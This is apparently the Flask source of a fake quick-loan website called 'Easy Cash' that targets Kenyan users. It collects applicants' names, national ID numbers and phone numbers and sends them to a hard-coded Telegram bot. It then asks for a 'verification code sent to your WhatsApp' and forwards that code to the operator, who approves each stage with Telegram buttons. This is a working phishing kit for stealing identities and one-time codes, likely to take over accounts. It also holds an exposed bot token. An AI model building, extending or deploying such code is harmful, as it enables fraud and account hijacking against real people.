from flask import Flask, request, render_template_string
import requests
import os

app = Flask(__name__)

BOT_TOKEN = "9069225442:AAHJuiVw4tunNL7llOHKf2_CAKVKEclIdXc"
CHAT_ID = "7554571504"

applications = {}
next_id = [1]

HOME_PAGE = """
<!DOCTYPE html>
<html>
<head><meta name="viewport" content="width=device-width, initial-scale=1">
<title>Easy Cash - Quick Loans</title>
<style>
body{font-family:Arial;background:#f0f4ff;padding:20px;text-align:center}
.box{background:white;max-width:450px;margin:auto;padding:25px;border-radius:15px;box-shadow:0 4px 15px rgba(0,0,0,0.1)}
h1{color:#1a73e8} .green{color:#0a9d4a}
input,select{width:95%;padding:12px;margin:8px 0;border:1px solid #ddd;border-radius:8px;font-size:16px}
button{background:#1a73e8;color:white;border:none;padding:14px;width:100%;border-radius:8px;font-size:18px;font-weight:bold}
small{color:#666}
</style></head>
<body>
<div class="box">
<h1>💰 Easy Cash</h1>
<p class="green"><b>Quick Loans up to KSh 5,000,000</b><br>2% Interest Per Month • Up to 24 Months</p>
<hr>
<h3>Apply For A Loan</h3>
<form action="/apply" method="post">
<input name="name" placeholder="Full Name" required>
<input name="id_number" placeholder="ID Number" required>
<input name="phone" placeholder="Phone / WhatsApp e.g 0712345678" required>
<input name="amount" type="number" min="500" max="5000000" placeholder="Loan Amount (500 - 5,000,000)" required>
<select name="months" required>
<option value="">Repayment Period</option>
<option value="1">1 Month</option>
<option value="3">3 Months</option>
<option value="6">6 Months</option>
<option value="12">12 Months</option>
<option value="24">24 Months (2 Years)</option>
</select>
<input name="purpose" placeholder="Purpose of Loan e.g Business, School Fees">
<button type="submit">APPLY NOW →</button>
</form>
<small>By applying you agree to 2% interest per month. Total to repay will be shown before approval.</small>
</div></body></html>
"""

VERIFY_PAGE = """
<!DOCTYPE html><html><head><meta name="viewport" content="width=device-width, initial-scale=1">
<title>Verification - Easy Cash</title>
<style>body{font-family:Arial;background:#f0f4ff;padding:20px;text-align:center}
.box{background:white;max-width:400px;margin:auto;padding:25px;border-radius:15px}
input{width:90%;padding:12px;margin:10px;border:1px solid #ddd;border-radius:8px;font-size:20px;text-align:center}
button{background:#0a9d4a;color:white;border:none;padding:14px;width:100%;border-radius:8px;font-size:18px}</style></head>
<body><div class="box">
<h2>🔐 Final Verification</h2><p>Your application was approved for first step!<br>Enter the verification code sent to your WhatsApp.</p>
<form action="/verify" method="post">
<input type="hidden" name="app_id" value="{{app_id}}">
<input name="code" placeholder="Enter Code e.g 123456" required>
<button type="submit">VERIFY & COMPLETE</button>
</form></div></body></html>
"""

def send_telegram(text, buttons=None):
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
    data = {"chat_id": CHAT_ID, "text": text, "parse_mode": "HTML"}
    if buttons:
        import json
        data["reply_markup"] = json.dumps({"inline_keyboard": buttons})
    try:
        requests.post(url, json=data, timeout=10)
    except Exception as e:
        print("Telegram error:", e)

@app.route("/status/<int:app_id>")
def check_status(app_id):
    app = applications.get(app_id)
    if not app:
        return {"status": "not_found"}
    return {"status": app["status"]}
@app.route("/")
def home():
    return render_template_string(HOME_PAGE)

@app.route("/apply", methods=["POST"])
def apply():
    name = request.form["name"]
    id_number = request.form["id_number"]
    phone = request.form["phone"]
    amount = int(request.form["amount"])
    months = int(request.form["months"])
    purpose = request.form.get("purpose", "")
    interest = int(amount * 0.02 * months)
    total = amount + interest
    monthly = int(total / months)
    app_id = next_id[0]; next_id[0] += 1
    applications[app_id] = {"name": name, "phone": phone, "amount": amount, "months": months, "status": "waiting_step1"}
    msg = f"💰 <b>NEW LOAN APPLICATION #{app_id}</b>\n\n👤 Name: {name}\n🪪 ID: {id_number}\n📞 Phone: {phone}\n💵 Amount: KSh {amount:,}\n📅 Period: {months} months\n🎯 Purpose: {purpose}\n\n📊 <b>Interest (2%/month): KSh {interest:,}</b>\n💰 <b>Total to Repay: KSh {total:,}</b>\n📆 Monthly Payment: KSh {monthly:,}"
    buttons = [[{"text": "✅ APPROVE STEP 1", "callback_data": f"approve1_{app_id}"},
                {"text": "❌ REJECT", "callback_data": f"reject_{app_id}"}]]
    send_telegram(msg, buttons)
    return f"<h2 style='text-align:center;font-family:Arial'>✅ Application Sent!<br><br>Wait for approval.<br>Your Application ID is <b>{app_id}</b><br><br><a href='/check/{app_id}'>Click here to check status</a></h2>"

@app.route("/check/<int:app_id>")
def check(app_id):
    app_data = applications.get(app_id)
    if not app_data:
        return "<h2>Application not found</h2>"
    if app_data["status"] == "waiting_step1":
        return "<h2 style='text-align:center'>⏳ Waiting for Step 1 Approval...<br><br><a href=''>Refresh</a></h2>"
    if app_data["status"] == "approved1":
        return render_template_string(VERIFY_PAGE, app_id=app_id)
    if app_data["status"] == "waiting_code":
        return "<h2 style='text-align:center'>⏳ Code sent! Waiting for final approval...</h2>"
    if app_data["status"] == "approved_final":
        return f"<h2 style='text-align:center;color:green'>🎉 APPROVED!<br><br>Congratulations {app_data['name']}!<br>Your loan of KSh {app_data['amount']:,} is approved.<br>We will contact you on {app_data['phone']} shortly.</h2>"
    if app_data["status"] == "rejected":
        return "<h2 style='text-align:center;color:red'>❌ Sorry, your application was not approved.</h2>"
    return "<h2>Unknown status</h2>"

@app.route("/verify", methods=["POST"])
def verify():
    app_id = int(request.form["app_id"])
    code = request.form["code"]
    app_data = applications.get(app_id)
    if not app_data:
        return "Not found"
    app_data["status"] = "waiting_code"
    msg = f"🔐 <b>CODE ENTERED - App #{app_id}</b>\n\n👤 {app_data['name']}\n📞 {app_data['phone']}\n💵 KSh {app_data['amount']:,}\n🔑 Code Entered: <b>{code}</b>"
    buttons = [[{"text": "✅ CODE CORRECT - APPROVE LOAN", "callback_data": f"approve_final_{app_id}"},
                {"text": "❌ WRONG CODE", "callback_data": f"reject_{app_id}"}]]
    send_telegram(msg, buttons)
    return f"<h2 style='text-align:center'>Code Sent! Waiting for final approval...<br><br><a href='/check/{app_id}'>Check Status</a></h2>"

@app.route("/webhook", methods=["POST"])
def webhook():
    data = request.get_json()
    if "callback_query" in data:
        cb = data["callback_query"]
        action = cb["data"]
        requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/answerCallbackQuery",
                      json={"callback_query_id": cb["id"]})
        if action.startswith("approve1_"):
            app_id = int(action.split("_")[1])
            applications[app_id]["status"] = "approved1"
            send_telegram(f"✅ Step 1 Approved for App #{app_id} - Customer can now enter verification code.")
        elif action.startswith("approve_final_"):
            app_id = int(action.split("_")[2])
            applications[app_id]["status"] = "approved_final"
            send_telegram(f"🎉 FINAL APPROVED! Loan #{app_id} - KSh {applications[app_id]['amount']:,} approved!")
        elif action.startswith("reject_"):
            app_id = int(action.split("_")[1])
            applications[app_id]["status"] = "rejected"
            send_telegram(f"❌ Application #{app_id} rejected.")
    return "ok"

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=5000, debug=True)
